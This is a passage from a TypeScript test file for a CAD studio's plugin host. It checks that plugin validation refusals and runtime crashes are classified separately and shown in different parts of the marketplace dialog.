    fallbackExecutor: () => ({ shouldNotRun: true }),
  });
  assert.equal(hostReject.ok, false);
  if (!hostReject.ok) {
    assert.equal(hostReject.kind, 'invalid-input');
    assert.equal(hostReject.code, 'PLUGIN_PER_FRAME_HOOK_FORBIDDEN');
    assert.equal(hostReject.shouldOpenCrashDialog, false);
  }

  // paramSchemaToDeclarativeUiSchema produces a valid declarative UI schema
  const derived = paramSchemaToDeclarativeUiSchema(
    'barocss-gears-pro',
    'BaroCSS Gears Pro',
    {
      teeth: { kind: 'integer', label: 'Teeth', default: 20, min: 6, max: 100 },
      moduleMm: { kind: 'length', label: 'Module', defaultMm: 2, minMm: 0.5, maxMm: 10 },
      helical: { kind: 'boolean', label: 'Helical', default: false },
    },
    'gear:generate',
  );
  assert.equal(validatePluginUiSchema(derived).ok, true);
});

test('Issue #2384 (6): invalid-input vs crash taxonomy separates validation refusals from crashes end-to-end and in PluginMarketplaceDialog', async () => {
  // Direct taxonomy matrix
  const invalidCases: unknown[] = [
    new PluginInvalidInputError('PLUGIN_INVALID_PARAMS', 'teeth must be >= 6'),
    new Error('PLUGIN_INVALID_PARAMS: negative width'),
    new Error('PLUGIN_INVALID_COMMAND: unknown command'),
    new Error('PLUGIN_PER_FRAME_HOOK_FORBIDDEN: onFrame is forbidden'),
    new Error('Invalid plugin dimension value: -3'),
  ];
  for (const err of invalidCases) {
    const classified = classifyPluginExecutionError(err);
    assert.equal(classified.kind, 'invalid-input');
    assert.equal(classified.shouldOpenCrashDialog, false);
  }

  const crashCases: unknown[] = [
    new PluginCrashError('PLUGIN_WORKER_TIMEOUT', 'timed out', { timedOut: true }),
    new PluginCrashError('PLUGIN_MEMORY_BUDGET_EXCEEDED', 'memory cap exceeded', { memoryExceeded: true }),
    new TypeError('Cannot read properties of undefined (reading "faces")'),
    new RangeError('Array buffer allocation failed'),
    new Error('PLUGIN_CAPABILITY_DENIED: missing brep:write'),
    new Error('Unexpected native kernel fault'),
  ];
  for (const err of crashCases) {
    const classified = classifyPluginExecutionError(err);
    assert.equal(classified.kind, 'crash');
    assert.equal(classified.shouldOpenCrashDialog, true);
  }

  // End-to-end Studio plugin host: invalid-input refusal NEVER triggers crash dialog classification
  const baseEntry = OFFLINE_FALLBACK_REGISTRY.plugins[0]!;
  const loadedInvalidParams: LoadedStudioPlugin = {
    id: 'test.invalid.input.2384',
    entry: { ...baseEntry, id: 'test.invalid.input.2384', name: 'Validation Test Plugin' },
    descriptor: {
      manifest: {
        id: 'test.invalid.input.2384',
        name: 'Validation Test Plugin',
        version: '1.0.0',
        author: 'Test',
        license: 'MIT',
        description: 'Rejects negative radius as invalid-input',
        permissions: ['brep:write'],
      },
      operations: [
        {
          kind: 'validate_test_op',
          params: {},
          handler: () => () => ({ brep: null }),
        } as never,
      ],
      validateParams: (_kind: string, values: Readonly<Record<string, unknown>>) => {
        if (Number(values.radius) <= 0) {
          return { ok: false as const, errors: ['radius must be > 0'] };
        }
        return { ok: true as const, values };
      },
    } as unknown as LoadedStudioPlugin['descriptor'],
    moduleExports: {},
    paramSchema: {},
    verifiedSha384: baseEntry.sha384 ?? '',
    sriStatus: 'verified',
    isolationMode: 'isolated-host-eval',
    capabilityEnforcer: createStudioCapabilityEnforcer('test.invalid.input.2384', ['brep:write']),
    dispose: () => {},
  };

  let caughtInvalid: unknown = null;
  try {
    await executeLoadedPluginIntoDocAsync(emptyDoc(), loadedInvalidParams, { radius: -5 });
  } catch (err) {
    caughtInvalid = err;
  }
  assert.ok(caughtInvalid, 'invalid parameter values must fail validation');
  const classifiedInvalid = classifyPluginExecutionError(caughtInvalid);
  assert.equal(classifiedInvalid.kind, 'invalid-input');
  assert.equal(classifiedInvalid.code, 'PLUGIN_INVALID_PARAMS');
  assert.equal(classifiedInvalid.shouldOpenCrashDialog, false);

  // End-to-end Studio plugin host: runtime exception classifies as crash (shouldOpenCrashDialog: true)
  const loadedCrashing: LoadedStudioPlugin = {
    ...loadedInvalidParams,
    id: 'test.crash.2384',
    descriptor: {
      ...(loadedInvalidParams.descriptor as unknown as Record<string, unknown>),
      validateParams: (_kind: string, values: Readonly<Record<string, unknown>>) => ({ ok: true as const, values }),
      operations: [
        {
          kind: 'crash_test_op',
          params: {},
          handler: () => {
            throw new TypeError('Simulated unexpected plugin crash');
          },
        } as never,
      ],
    } as unknown as LoadedStudioPlugin['descriptor'],
    capabilityEnforcer: createStudioCapabilityEnforcer('test.crash.2384', ['brep:write']),
  };

  let caughtCrash: unknown = null;
  try {
    await executeLoadedPluginIntoDocAsync(emptyDoc(), loadedCrashing, { radius: 10 });
  } catch (err) {
    caughtCrash = err;
  }
  assert.ok(caughtCrash, 'unexpected runtime exception must reject');
  const classifiedCrash = classifyPluginExecutionError(caughtCrash);
  assert.equal(classifiedCrash.kind, 'crash');
  assert.equal(classifiedCrash.shouldOpenCrashDialog, true);

  // Verify PluginMarketplaceDialog wires inline invalid-input feedback separately from crash dialog
  const dialogSrc = readFileSync(
    path.resolve(import.meta.dirname, '../src/ui/PluginMarketplaceDialog.tsx'),
    'utf8',
  );
  assert.match(dialogSrc, /classifyPluginExecutionError/);
  assert.match(dialogSrc, /validatePluginUiSchema/);
  assert.match(dialogSrc, /data-plugin-invalid-input-feedback="true"/);
  assert.match(dialogSrc, /data-plugin-crash-dialog="true"/);
  assert.match(dialogSrc, /if\s*\(failure\.shouldOpenCrashDialog\)/);
});
